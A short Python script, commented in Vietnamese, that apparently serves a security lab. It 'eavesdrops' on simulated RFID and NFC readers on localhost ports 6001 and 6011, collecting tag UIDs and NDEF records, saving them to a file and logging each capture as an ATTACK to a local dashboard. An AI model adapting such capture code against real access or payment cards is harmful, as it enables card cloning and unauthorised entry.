#!/usr/bin/env python3
"""RFID/NFC Passive Eavesdropper — thu thập UID từ xa"""

import socket, json, time, requests
from datetime import datetime
from colorama import Fore, init
init(autoreset=True)

CAPTURE_FILE = 'uid_capture.json'
DASHBOARD    = 'http://localhost:8080/api/log'
captured_uids = []

def log_dashboard(proto, msg, cls):
    try:
        requests.post(DASHBOARD, json={
            't': time.strftime('%H:%M:%S'),
            'proto': proto, 'msg': msg, 'cls': cls
        }, timeout=0.5)
    except:
        pass

def sniff_rfid():
    s = socket.socket(); s.settimeout(2)
    s.connect(('127.0.0.1', 6001))
    s.send(json.dumps({'cmd': 'QUERY'}).encode())
    resp = json.loads(s.recv(512).decode()); s.close()
    return resp

def sniff_nfc():
    s = socket.socket(); s.settimeout(2)
    s.connect(('127.0.0.1', 6011))
    s.send(json.dumps({'cmd': 'GET_UID'}).encode())
    uid_resp = json.loads(s.recv(512).decode())
    s.send(json.dumps({'cmd': 'READ_NDEF'}).encode())
    ndef_resp = json.loads(s.recv(2048).decode())
    s.close()
    return uid_resp, ndef_resp

print(f'{Fore.RED}[EAVESDROP] Starting passive scan...')
print(f'{Fore.RED}[EAVESDROP] Target: RFID :6001 + NFC :6011\n')

# ── Log bắt đầu tấn công ──
log_dashboard('SYSTEM', '[ATTACK START] Eavesdropping — passive scan RFID+NFC', 'ATTACK')

for i in range(5):
    ts = datetime.now().strftime('%H:%M:%S.%f')[:12]

    # Nghe lén RFID
    try:
        rfid = sniff_rfid()
        uid  = rfid.get('uid', 'N/A')
        print(f'{Fore.RED}[{ts}] RFID CAPTURED: UID={uid} type={rfid.get("type")}')
        captured_uids.append({'ts': ts, 'proto': 'RFID', 'uid': uid})
        # ── Log lên dashboard ──
        log_dashboard('RFID',
            f'[EAVESDROP] RFID CAPTURED UID={uid} type={rfid.get("type")}',
            'ATTACK')
    except:
        pass

    # Nghe lén NFC
    try:
        uid_r, ndef_r = sniff_nfc()
        nfc_uid = uid_r.get('uid', 'N/A')
        records = ndef_r.get('records', [])
        print(f'{Fore.RED}[{ts}] NFC CAPTURED: UID={nfc_uid}')
        for rec in records:
            val = rec.get('value', rec.get('data', ''))[:60]
            print(f'  -> {rec["type"]}: {val}')
        captured_uids.append({'ts': ts, 'proto': 'NFC', 'uid': nfc_uid, 'ndef': records})
        # ── Log lên dashboard ──
        log_dashboard('NFC',
            f'[EAVESDROP] NFC CAPTURED UID={nfc_uid} records={len(records)}',
            'ATTACK')
    except:
        pass

    time.sleep(1)

import json as _json
with open(CAPTURE_FILE, 'w') as f:
    _json.dump(captured_uids, f, indent=2)

print(f'\n{Fore.RED}[EAVESDROP] Saved {len(captured_uids)} captures to {CAPTURE_FILE}')
log_dashboard('SYSTEM',
    f'[EAVESDROP DONE] {len(captured_uids)} UIDs captured → saved to {CAPTURE_FILE}',
    'ATTACK')